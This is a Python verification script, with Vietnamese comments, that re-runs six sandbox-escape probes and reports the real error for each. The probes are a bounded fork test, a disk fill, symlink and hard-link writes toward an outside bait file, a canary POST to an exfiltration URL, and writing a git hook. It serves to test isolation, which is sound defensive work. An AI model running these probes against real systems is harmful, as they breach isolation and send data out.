"""Kiểm định "blocked": chạy lại từng bước của 6 probe nhưng IN RA errno/thông điệp thật thay vì chỉ blocked/LEAKED.

Chạy ở ba nơi để có đối chứng: ngoài sandbox (đối chứng dương), trong srt, trong container.
Có giới hạn như probes.py (500 process sleep 5s, 256 MB ghi vào /tmp, dọn sạch). Không đụng gì ngoài WORKSPACE, /tmp và file mồi.
"""
import errno
import json
import os
import subprocess
import sys
import urllib.error
import urllib.request

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from probes import EXFIL_URL, OUTSIDE, WORKSPACE  # noqa: E402


def name(e: BaseException) -> str:
    n = getattr(e, "errno", None)
    return f"{errno.errorcode.get(n, n)}: {e}" if n else f"{type(e).__name__}: {e}"


def fork(n=500):
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return {"made": len(procs), "error": None}
    except OSError as e:
        return {"made": len(procs), "error": name(e)}
    finally:
        for p in procs:
            p.kill()
            p.wait()


def disk(mb=256):
    """Như disk_probe: thử /tmp trước, nếu không ghi được thì sang WORKSPACE. Ghi lại từng lần thử."""
    attempts = []
    for d in ("/tmp", WORKSPACE):
        path, done = os.path.join(d, "d24_verify_fill.bin"), 0
        try:
            with open(path, "wb") as f:
                for _ in range(mb):
                    f.write(os.urandom(1 << 20))
                    f.flush()
                    done += 1
            attempts.append({"dir": d, "mb_written": done, "error": None})
            break
        except OSError as e:
            attempts.append({"dir": d, "mb_written": done, "error": name(e)})
            if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):
                break                                    # đúng lỗi hết chỗ: không cần thử chỗ khác
        finally:
            if os.path.exists(path):
                os.remove(path)
    return {"attempts": attempts}


def link(make, label):
    lk = os.path.join(WORKSPACE, "d24_verify_" + label)
    r = {"outside_target_exists": os.path.exists(OUTSIDE), "create": None, "write_through": None}
    try:
        make(OUTSIDE, lk)
        r["create"] = "ok"
    except OSError as e:
        r["create"] = name(e)
        return r
    try:
        with open(lk, "a") as f:
            f.write("")                                  # mở để ghi (append rỗng): không đổi nội dung file mồi
        r["write_through"] = "ok"
    except OSError as e:
        r["write_through"] = name(e)
    finally:
        if os.path.lexists(lk):
            os.remove(lk)
    return r


def exfil(canary):
    try:
        r = urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return {"http": r.status, "error": None}
    except urllib.error.HTTPError as e:
        return {"http": e.code, "error": f"HTTPError {e.code}", "x_proxy_error": e.headers.get("X-Proxy-Error")}
    except OSError as e:
        reason = getattr(e, "reason", e)
        return {"http": None, "error": f"{type(e).__name__}: {reason}"}


def git_hook():
    hooks = os.path.join(WORKSPACE, ".git", "hooks")
    r = {"sibling_write": None, "hook_write": None}
    sib = os.path.join(WORKSPACE, ".d24_verify_sibling")
    try:
        open(sib, "w").write("x")
        r["sibling_write"] = "ok"
    except OSError as e:
        r["sibling_write"] = name(e)
    finally:
        if os.path.exists(sib):
            os.remove(sib)
    made_git = not os.path.exists(os.path.join(WORKSPACE, ".git"))
    made_hooks = not os.path.exists(hooks)
    hook = os.path.join(hooks, "pre-commit")
    try:
        os.makedirs(hooks, exist_ok=True)
        open(hook, "w").write("#!/bin/sh\nexit 0\n")
        r["hook_write"] = "ok"
    except OSError as e:
        r["hook_write"] = name(e)
    finally:
        for p, d in ((hook, False), (hooks, made_hooks), (os.path.join(WORKSPACE, ".git"), made_git)):
            try:
                os.rmdir(p) if d else (os.path.isfile(p) and os.remove(p))
            except OSError:
                pass
    return r


if __name__ == "__main__":
    canary = sys.argv[1] if len(sys.argv) > 1 else "LOGIX_CANARY_0000000000000000"
    out = {
        "fork_bomb": fork(),
        "disk_fill": disk(),
        "symlink_traversal": link(os.symlink, "sym"),
        "hard_link": link(os.link, "hard"),
        "exfiltration": exfil(canary),
        "git_hook": git_hook(),
    }
    json.dump(out, sys.stdout, indent=2, ensure_ascii=False)
    print()
